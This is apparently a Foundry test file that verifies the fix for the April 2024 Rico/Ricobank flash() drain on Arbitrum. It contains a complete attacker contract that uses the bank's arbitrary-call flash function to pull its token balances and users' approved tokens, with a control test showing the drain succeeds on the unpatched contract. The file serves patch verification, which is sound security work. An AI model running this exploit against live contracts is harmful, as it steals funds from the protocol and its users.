// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Rico / Ricobank flash() drain (Arbitrum, April 2024).
//
// The fix (patch/fix.diff) is Ricobank's own commit c2e2b04 "rm flash (#25)": the Vat
// facet no longer has flash(address code, bytes data), the function that made the bank
// `call` a caller-chosen address with caller-chosen calldata. The patched runtime in
// patch/runtime/<address>.hex is the patched Vat source compiled with the on-chain
// contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched"
// mode. BankDiamond still routes the flash selector to the Vat facet address, which now
// has no matching function, so the call reverts with empty data.
//
// Run: _shared/run_poc.sh 2024-04-Rico_exp --match-path test/Rico_patch.sol -vv

interface IERC20Like {
    function balanceOf(address owner) external view returns (uint256);
    function allowance(address owner, address spender) external view returns (uint256);
    function approve(address spender, uint256 value) external returns (bool);
    function transfer(address to, uint256 value) external returns (bool);
    function transferFrom(address from, address to, uint256 value) external returns (bool);
}

interface IBankDiamond {
    function flash(address, bytes calldata) external returns (bytes memory result);
}

interface IUniV3Router {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams memory params) external payable returns (uint256 amountOut);
}

/// The Vat functions the functionality test uses (reached through BankDiamond).
interface IVat {
    function init(bytes32 ilk, address hook) external payable;
    function filk(bytes32 ilk, bytes32 key, bytes32 val) external payable;
    function frob(bytes32 i, address u, bytes calldata dink, int256 dart) external payable;
    function drip(bytes32 i) external payable;
    function urns(bytes32 i, address u) external view returns (uint256);
    function hookcallext(bytes32 i, bytes memory indata) external payable returns (bytes memory);
}

/// The DeFiHackLabs attack from test/Rico_exp.sol (inline in the test there), moved into
/// its own contract so it can run against both versions. Same calls, same order.
contract RicoAttacker {
    address constant BankDiamond = 0x598C6c1cd9459F882530FC9D7dA438CB74C6CB3b;
    address constant UniV3Router = 0xE592427A0AEce92De3Edee1F18E0157C05861564;

    address constant USDC_TOKEN = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
    address constant ARB_TOKEN = 0x912CE59144191C1204E64559FE8253a0e49E6548;
    address constant LINK_TOKEN = 0xf97f4df75117a78c1A5a0DBb814Af92458539FB4;
    address constant WSTETH_TOKEN = 0x5979D7b546E38E414F7E9822514be443A4800529;
    address constant WETH_TOKEN = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    address constant ARB_USDC_TOEKN = 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8;

    function run() external {
        transferTokens(USDC_TOKEN);
        transferTokens(ARB_TOKEN);
        transferTokens(LINK_TOKEN);
        transferTokens(WSTETH_TOKEN);
        transferTokens(WETH_TOKEN);
        transferTokens(ARB_USDC_TOEKN);

        transferFromOwner(0x512E07A093aAA20Ba288392EaDF03838C7a4e522, USDC_TOKEN);
        transferFromOwner(0x83eCCb05386B2d10D05e1BaEa8aC89b5B7EA8290, USDC_TOKEN);
        transferFromOwner(0x7b782A4D552a8ceB3924005a786a1a358BA63f71, WSTETH_TOKEN);

        swapTokens(ARB_TOKEN);
        swapTokens(LINK_TOKEN);
        swapTokens(WSTETH_TOKEN);
        swapTokens(WETH_TOKEN);
        swapTokens(ARB_USDC_TOEKN);
    }

    function _getTransferData(address token) internal view returns (bytes memory data) {
        uint256 tokenBalance = IERC20Like(token).balanceOf(BankDiamond);
        data = abi.encodeWithSelector(IERC20Like.transfer.selector, address(this), tokenBalance);
    }

    function _getTransferFromData(address token, address user) internal view returns (bytes memory data) {
        uint256 tokenBalance = IERC20Like(token).balanceOf(BankDiamond);
        uint256 tokenAllowance = IERC20Like(token).allowance(user, BankDiamond);
        if (tokenBalance >= tokenAllowance) {
            data = abi.encodeWithSelector(IERC20Like.transferFrom.selector, user, address(this), tokenBalance);
        }
    }

    function transferTokens(address token) internal {
        IBankDiamond(BankDiamond).flash(token, _getTransferData(token));
    }

    function transferFromOwner(address owner, address token) internal {
        bytes memory callData = _getTransferFromData(token, owner);
        if (callData.length > 0) {
            IBankDiamond(BankDiamond).flash(token, callData);
        }
    }

    function swapTokens(address token) internal {
        uint256 tokenBalance = IERC20Like(token).balanceOf(address(this));
        IERC20Like(token).approve(UniV3Router, tokenBalance);

        IUniV3Router.ExactInputSingleParams memory params;
        params.tokenIn = token;
        params.tokenOut = USDC_TOKEN;
        params.fee = 3000;
        params.recipient = address(this);
        params.deadline = block.timestamp;
        params.amountIn = tokenBalance;
        params.amountOutMinimum = 0;
        params.sqrtPriceLimitX96 = 0;
        IUniV3Router(UniV3Router).exactInputSingle(params);
    }
}

/// A test collateral hook for the functionality test. Vat delegatecalls the ilk's hook;
/// this one reports the urn as not safer on a borrow (so Vat runs its safety check) and
/// reports ample collateral value from safehook.
contract TestHook {
    struct FHParams {
        address sender;
        bytes32 i;
        address u;
        bytes dink;
        int256 dart;
    }

    function frobhook(FHParams calldata p) external payable returns (bool safer) {
        return p.dart <= 0;
    }

    function safehook(bytes32, address) external pure returns (uint256 tot, uint256 cut, uint256 minttl) {
        return (1_000_000 * 1e45, 1_000_000 * 1e45, type(uint256).max);
    }
}

contract RicoPatchTest is Test {
    address constant BANK = 0x598C6c1cd9459F882530FC9D7dA438CB74C6CB3b; // BankDiamond (proxy)
    address constant VAT = 0xc6D7b37FE18A3Dd007F9b1C3b339B8c6043b3ccf; // Vat facet (vulnerable)
    address constant RICO = 0x5374EcC160A4bd68446B43B5A6B132F9c001C54C; // RICO Gem
    address constant USDC = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
    address constant ARB = 0x912CE59144191C1204E64559FE8253a0e49E6548;
    address constant LINK = 0xf97f4df75117a78c1A5a0DBb814Af92458539FB4;
    address constant WSTETH = 0x5979D7b546E38E414F7E9822514be443A4800529;
    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    address constant USDCE = 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8;
    string constant PATCHED_RUNTIME = "patch/runtime/0xc6d7b37fe18a3dd007f9b1c3b339b8c6043b3ccf.hex";

    uint256 constant RAY = 1e27;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 202_973_712);
        vm.label(BANK, "BankDiamond");
        vm.label(VAT, "Vat");
        vm.label(RICO, "RICO");
    }

    function _applyPatch() internal {
        vm.etch(VAT, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _tokens() internal pure returns (address[6] memory t) {
        t = [USDC, ARB, LINK, WSTETH, WETH, USDCE];
    }

    function _bankBalances() internal view returns (uint256[6] memory b) {
        address[6] memory t = _tokens();
        for (uint256 k; k < 6; ++k) {
            b[k] = IERC20Like(t[k]).balanceOf(BANK);
        }
    }

    /// Control: on the original Vat the attack empties the bank and nets ~15,068 USDC.
    function test_vulnerable_flashDrainsBank() public {
        uint256[6] memory before = _bankBalances();
        RicoAttacker attacker = new RicoAttacker();
        attacker.run();
        uint256 profit = IERC20Like(USDC).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: bank USDC before", before[0], 6);
        emit log_named_decimal_uint("vulnerable: bank USDC after", IERC20Like(USDC).balanceOf(BANK), 6);
        emit log_named_decimal_uint("vulnerable: attacker USDC", profit, 6);
        uint256[6] memory afterB = _bankBalances();
        for (uint256 k; k < 6; ++k) {
            assertGt(before[k], 0, "bank held the token");
            assertEq(afterB[k], 0, "bank drained of every token");
        }
        assertGt(profit, 15_000e6, "attacker nets > 15,000 USDC");
    }

    /// Patched: the first flash() call reverts; the bank keeps every token.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256[6] memory before = _bankBalances();
        RicoAttacker attacker = new RicoAttacker();
        vm.expectRevert(bytes(""));
        attacker.run();
        uint256[6] memory afterB = _bankBalances();
        for (uint256 k; k < 6; ++k) {
            assertEq(afterB[k], before[k], "bank balance unchanged");
        }
        assertEq(IERC20Like(USDC).balanceOf(address(attacker)), 0, "attacker gets no USDC");
        emit log_named_decimal_uint("patched: bank USDC kept", afterB[0], 6);
        emit log_named_decimal_uint("patched: bank ARB kept", afterB[1], 18);
        emit log_named_decimal_uint("patched: attacker USDC", IERC20Like(USDC).balanceOf(address(attacker)), 6);
    }

    /// Patched: the rest of the Vat still works. A governance-created ilk, a borrow and a
    /// partial repay run through BankDiamond into the patched Vat facet and mint/burn RICO.
    ///
    /// The offline fork state only holds the storage the PoC touched, so the diamond's
    /// selector routes for these Vat functions, the owner and the global ceil/par are
    /// written here with vm.store, using the same diamond/Vat storage layout as on-chain.
    function test_patched_cdpBorrowAndRepayStillWork() public {
        _applyPatch();

        // BankDiamond routing: facets[selector] = Vat (SolidState DiamondBaseStorage).
        bytes32 diamondSlot = keccak256("solidstate.contracts.storage.DiamondBase");
        bytes4[6] memory sels = [
            IVat.init.selector,
            IVat.filk.selector,
            IVat.frob.selector,
            IVat.drip.selector,
            IVat.urns.selector,
            IVat.hookcallext.selector
        ];
        for (uint256 k; k < sels.length; ++k) {
            vm.store(BANK, keccak256(abi.encode(sels[k], diamondSlot)), bytes32(bytes20(VAT)));
        }
        // Owner (SolidState OwnableStorage) = a governance address for the setup calls.
        address gov = makeAddr("governance");
        vm.store(BANK, keccak256("solidstate.contracts.storage.Ownable"), bytes32(uint256(uint160(gov))));
        // VatStorage globals: ceil (offset 6) and par (offset 7).
        uint256 vatPos = uint256(keccak256(abi.encodePacked(bytes32("vat.0"))));
        vm.store(BANK, bytes32(vatPos + 6), bytes32(uint256(1_000_000e18)));
        vm.store(BANK, bytes32(vatPos + 7), bytes32(RAY));

        bytes32 ilk = "test";
        TestHook hook = new TestHook();
        vm.startPrank(gov);
        IVat(BANK).init(ilk, address(hook));
        IVat(BANK).filk(ilk, "line", bytes32(uint256(1_000_000 * 1e45)));
        vm.stopPrank();

        address alice = makeAddr("alice");
        uint256 supplyBefore = IERC20Like(RICO).balanceOf(alice);
        vm.prank(alice);
        IVat(BANK).frob(ilk, alice, "", int256(100e18));
        assertEq(IVat(BANK).urns(ilk, alice), 100e18, "debt recorded");
        assertEq(IERC20Like(RICO).balanceOf(alice), supplyBefore + 100e18, "borrowed RICO minted");

        vm.prank(alice);
        IVat(BANK).frob(ilk, alice, "", -int256(50e18));
        assertEq(IVat(BANK).urns(ilk, alice), 50e18, "debt reduced");
        // paydown burns one extra wei in the system's favour
        assertEq(IERC20Like(RICO).balanceOf(alice), supplyBefore + 50e18 - 1, "repaid RICO burned");

        IVat(BANK).drip(ilk);
        emit log_named_decimal_uint("patched: alice debt after repay", IVat(BANK).urns(ilk, alice), 18);
        emit log_named_decimal_uint("patched: alice RICO", IERC20Like(RICO).balanceOf(alice), 18);
    }
}
